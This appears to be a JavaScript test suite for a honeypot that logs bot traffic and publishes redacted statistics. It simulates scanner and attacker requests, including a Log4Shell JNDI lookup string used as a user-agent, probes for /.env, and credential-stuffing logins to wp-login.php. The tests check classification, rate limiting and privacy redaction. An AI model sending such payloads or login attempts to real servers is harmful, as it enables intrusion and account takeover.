import { test, beforeEach } from "node:test";
import assert from "node:assert/strict";
import { handle, maintenance } from "../src/app.js";
import { loadConfig } from "../src/config.js";
import { resetCachesForTests, flushDropped } from "../src/store.js";
import { openD1 } from "../selfhost/d1-sqlite.mjs";

const LAUNCH = Date.UTC(2026, 0, 10, 12, 0, 0);
const MIN = 60000;
const BROWSER = "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0";

let env;
beforeEach(() => {
  resetCachesForTests();
  env = { DB: openD1(":memory:"), LAUNCH_TIME: new Date(LAUNCH).toISOString(), DASHBOARD_HOSTS: "dash.test", STATS_CACHE_SECONDS: "0", IGNORE_TOKEN: "let-me-in" };
});

async function hit(path, { at, ip = "198.51.100.10", method = "GET", ua = BROWSER, body, contentType, headers = {}, country = "NL", asn = 64501, asOrg = "Example Hosting" } = {}) {
  const h = new Headers({ "user-agent": ua, ...headers });
  if (contentType) h.set("content-type", contentType);
  const req = new Request(`https://trap.test${path}`, { method, headers: h, body });
  return handle(req, env, null, { ip, country, asn, asOrg, proto: "HTTP/1.1", tls: "TLSv1.3", now: at }, null);
}

async function stats(at) {
  const res = await handle(new Request("https://dash.test/api/stats"), env, null, { now: at }, null);
  assert.equal(res.status, 200);
  return res.json();
}

async function live(at) {
  const res = await handle(new Request("https://dash.test/api/live"), env, null, { now: at }, null);
  return (await res.json()).events;
}

async function dumpAll() {
  const tables = ["meta", "events", "bots", "agg_hour", "agg_path", "agg_ua", "agg_country", "agg_asn", "agg_tag", "agg_botname", "agg_form", "agg_user", "agg_first", "daily"];
  let out = "";
  for (const t of tables) out += JSON.stringify((await env.DB.prepare(`SELECT * FROM ${t}`).all()).results);
  return out;
}

test("a small attack story ends up in the stats", async () => {
  await hit("/.env", { at: LAUNCH + 4 * MIN, ip: "203.0.113.5", ua: "Mozilla/5.0 zgrab/0.x" });
  await hit("/", { at: LAUNCH + 9 * MIN, ip: "203.0.113.5", ua: "Mozilla/5.0 zgrab/0.x" });
  await hit("/robots.txt", { at: LAUNCH + 70 * MIN, ip: "192.0.2.80", ua: "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", asn: 15169, asOrg: "Google LLC", country: "US" });
  await hit("/index.php", { at: LAUNCH + 80 * MIN, ip: "198.51.100.22", ua: "${jndi:ldap://198.51.100.99/x}" });
  await hit("/wp-login.php", { at: LAUNCH + 90 * MIN, ip: "198.51.100.23", method: "POST", contentType: "application/x-www-form-urlencoded", body: "log=admin&pwd=VeryPrivate-PW-77" });
  await hit("/wp-login.php", { at: LAUNCH + 91 * MIN, ip: "198.51.100.23", method: "POST", contentType: "application/x-www-form-urlencoded", body: "log=margaret.h&pwd=admin" });

  const s = await stats(LAUNCH + 120 * MIN);
  assert.equal(s.totals.requests, 6);
  assert.equal(s.totals.bots, 4);
  assert.equal(s.firstBot.delayMs, 4 * MIN);
  assert.equal(s.firstBot.category, "vulnerability_scanner");
  assert.equal(s.firstBot.path, "/.env");
  assert.equal(s.delays.count, 4);
  assert.equal(s.delays.medianMs, 70 * MIN);
  assert.equal(s.delays.avgMs, Math.round((4 + 70 + 80 + 90) / 4 * MIN));
  const cats = Object.fromEntries(s.categories.map((c) => [c.category, c.n]));
  assert.deepEqual(cats, { vulnerability_scanner: 1, internet_scanner: 1, search_crawler: 1, exploit_attempt: 1, credential_stuffer: 2 });
  assert.equal(s.goodBots[0].name, "Googlebot");
  assert.equal(s.goodBots[0].verified, 1);
  assert.ok(s.attacks.some((a) => a.tag === "log4shell"));
  assert.ok(s.topPaths.some((p) => p.path === "/.env" && p.tag === "env_file"));
  assert.equal(s.forms.byKind[0].kind, "login");
  assert.equal(s.forms.byKind[0].n, 2);
  assert.equal(s.forms.byKind[0].commonPasswords, 1);
  assert.deepEqual(s.forms.usernames, [{ user: "admin", n: 1 }]);
  const recent = s.forms.recent;
  assert.equal(recent.length, 2);
  assert.equal(recent[0].user, "[hidden, 10 chars]");
  assert.equal(recent[0].passwordLength, 5);
  assert.equal(recent[1].passwordLength, 17);

  // Nothing sensitive in the public output or in the database.
  const pub = JSON.stringify(s) + JSON.stringify(await live(LAUNCH + 120 * MIN));
  const db = await dumpAll();
  for (const secret of ["VeryPrivate-PW-77", "margaret", "203.0.113.5", "198.51.100.22", "198.51.100.99", "192.0.2.80"]) {
    assert.ok(!pub.includes(secret), `public output leaks ${secret}`);
    assert.ok(!db.includes(secret), `database leaks ${secret}`);
  }
});

test("the live feed is redacted and incremental", async () => {
  await hit("/a", { at: LAUNCH + MIN });
  await hit("/b?email=someone%40example.com", { at: LAUNCH + 2 * MIN, ip: "198.51.100.11" });
  const first = await live(LAUNCH + 3 * MIN);
  assert.equal(first.length, 2);
  assert.equal(first[0].path, "/b");
  assert.ok(!first[0].query.includes("someone"));
  assert.equal(first[0].bot.length, 6);
  assert.equal(first[0].prefix, undefined);
  const res = await handle(new Request(`https://dash.test/api/live?after=${first[0].id}`), env, null, { now: LAUNCH + 3 * MIN }, null);
  assert.equal((await res.json()).events.length, 0);
});

test("dashboard visits and ignored checks are not recorded", async () => {
  await handle(new Request("https://dash.test/"), env, null, { ip: "198.51.100.50", now: LAUNCH + MIN }, null);
  await handle(new Request("https://dash.test/.env"), env, null, { ip: "198.51.100.50", now: LAUNCH + MIN }, null);
  const res = await hit("/", { at: LAUNCH + 2 * MIN, headers: { "x-trap-ignore": "let-me-in" } });
  assert.equal(res.headers.get("x-trap-ignored"), "1");
  await hit("/", { at: LAUNCH + 2 * MIN, headers: { "x-trap-ignore": "wrong" } });
  const s = await stats(LAUNCH + 3 * MIN);
  assert.equal(s.totals.requests, 1);
});

test("one noisy bot cannot fill the database", async () => {
  for (let i = 0; i < 60; i++) await hit(`/scan/${i}`, { at: LAUNCH + 5 * MIN + i * 100, ip: "203.0.113.200" });
  // Only one request went past the limit to the database, the rest were counted in memory.
  const daily = await env.DB.prepare("SELECT seen, stored, limited FROM daily").first();
  assert.deepEqual({ ...daily }, { seen: 21, stored: 20, limited: 1 });
  await flushDropped(env.DB, LAUNCH + 6 * MIN, true);
  const s = await stats(LAUNCH + 10 * MIN);
  const cfg = loadConfig(env);
  assert.equal(s.totals.requests, 60);
  assert.equal(s.totals.stored, cfg.perBotPerMinute);
  assert.equal(s.totals.rateLimited, 60 - cfg.perBotPerMinute);
  assert.equal(s.totals.bots, 1);
  // A minute later the bot gets a fresh window.
  await hit("/later", { at: LAUNCH + 7 * MIN, ip: "203.0.113.200" });
  assert.equal((await stats(LAUNCH + 10 * MIN)).totals.stored, cfg.perBotPerMinute + 1);
});

test("retention removes old raw events but keeps the totals", async () => {
  env.RAW_RETENTION_DAYS = "1";
  await hit("/old", { at: LAUNCH + MIN });
  await hit("/new", { at: LAUNCH + 3 * 86400000 });
  await maintenance(env.DB, loadConfig(env), LAUNCH + 3 * 86400000 + MIN);
  const events = (await env.DB.prepare("SELECT path FROM events").all()).results.map((r) => r.path);
  assert.deepEqual(events, ["/new"]);
  const s = await stats(LAUNCH + 3 * 86400000 + 2 * MIN);
  assert.equal(s.totals.requests, 2);
  assert.ok(s.topPaths.some((p) => p.path === "/old"));
});

test("the salt rotates monthly and old salts are deleted", async () => {
  await hit("/", { at: LAUNCH + MIN, ip: "198.51.100.77" });
  resetCachesForTests();
  const nextMonth = Date.UTC(2026, 1, 3);
  await hit("/", { at: nextMonth, ip: "198.51.100.77" });
  const ids = (await env.DB.prepare("SELECT DISTINCT bot FROM events").all()).results;
  assert.equal(ids.length, 2, "same IP gets a new id in a new month");
  const bots = (await env.DB.prepare("SELECT id FROM bots").all()).results;
  assert.equal(bots.length, 1, "last month's bot rows are cleaned up");
  await maintenance(env.DB, loadConfig(env), nextMonth + MIN);
  const salts = (await env.DB.prepare("SELECT key FROM meta WHERE key LIKE 'salt:%'").all()).results.map((r) => r.key);
  assert.deepEqual(salts, ["salt:2026-02"]);
});

test("the dashboard API and robots.txt are served on the dashboard host", async () => {
  const robots = await handle(new Request("https://dash.test/robots.txt"), env, null, { now: LAUNCH }, null);
  assert.match(await robots.text(), /Allow: \//);
  const trapRobots = await hit("/robots.txt", { at: LAUNCH + MIN });
  assert.match(await trapRobots.text(), /Disallow: \/private\//);
  const post = await handle(new Request("https://dash.test/api/stats", { method: "POST" }), env, null, { now: LAUNCH }, null);
  assert.equal(post.status, 405);
});

test("dashboard path mode works on a single host", async () => {
  env.DASHBOARD_HOSTS = "";
  env.DASHBOARD_PATH = "/_dashboard";
  const redirect = await handle(new Request("https://trap.test/_dashboard"), env, null, { now: LAUNCH }, null);
  assert.equal(redirect.status, 301);
  const res = await handle(new Request("https://trap.test/_dashboard/api/stats"), env, null, { now: LAUNCH + MIN }, null);
  assert.equal(res.status, 200);
  assert.equal((await res.json()).totals.requests, 0);
});

test("stats are cached and shared through the database", async () => {
  env.STATS_CACHE_SECONDS = "60";
  await hit("/one", { at: LAUNCH + MIN });
  assert.equal((await stats(LAUNCH + 2 * MIN)).totals.requests, 1);
  await hit("/two", { at: LAUNCH + 2 * MIN + 1000, ip: "198.51.100.99" });
  assert.equal((await stats(LAUNCH + 2 * MIN + 30000)).totals.requests, 1, "served from cache");
  const row = await env.DB.prepare("SELECT value FROM meta WHERE key = 'stats_cache'").first();
  assert.ok(row && JSON.parse(row.value).body.totals.requests === 1);
  assert.equal((await stats(LAUNCH + 3 * MIN + 1000)).totals.requests, 2, "refreshed after the TTL");
});

test("delay buckets get coarser with time", async () => {
  const { delayBucket } = await import("../src/store.js");
  assert.equal(delayBucket(4 * MIN + 59000), 4);
  assert.equal(delayBucket(75 * MIN), 70);
  assert.equal(delayBucket(26 * 60 * MIN + 30 * MIN), 26 * 60);
});

test("a young trap gets a 10 minute timeline, an older one does not", async () => {
  env.STATS_CACHE_SECONDS = "0";
  await hit("/a", { at: LAUNCH + 3 * MIN });
  await hit("/.env", { at: LAUNCH + 14 * MIN, ip: "198.51.100.77" });
  const young = await stats(LAUNCH + 30 * MIN);
  assert.equal(young.early.size, 10 * MIN);
  const byBucket = Object.fromEntries(young.early.rows.map((r) => [r.b, r.n]));
  assert.deepEqual(byBucket, { 0: 1, 1: 1 });
  const old = await stats(LAUNCH + 13 * 60 * MIN);
  assert.equal(old.early, null);
});

test("the first arrival per kind is the earliest request, and mixed network names drop to the number", async () => {
  env.STATS_CACHE_SECONDS = "0";
  await hit("/later", { at: LAUNCH + 5 * MIN, ip: "198.51.100.31", asn: 64999, asOrg: "Customer A" });
  await hit("/earlier", { at: LAUNCH + 4 * MIN, ip: "198.51.100.32", asn: 64999, asOrg: "Customer A" });
  let s = await stats(LAUNCH + 10 * MIN);
  assert.equal(s.firstByCategory.find((f) => f.category === "unknown").path, "/earlier");
  assert.equal(s.asns.find((a) => a.asn === 64999).org, "Customer A");
  await hit("/x", { at: LAUNCH + 6 * MIN, ip: "198.51.100.33", asn: 64999, asOrg: "Big Cloud" });
  await hit("/y", { at: LAUNCH + 7 * MIN, ip: "198.51.100.34", asn: 64999, asOrg: null });
  s = await stats(LAUNCH + 20 * MIN);
  const net = s.asns.find((a) => a.asn === 64999);
  assert.equal(net.org, "");
  assert.equal(net.n, 4);
});
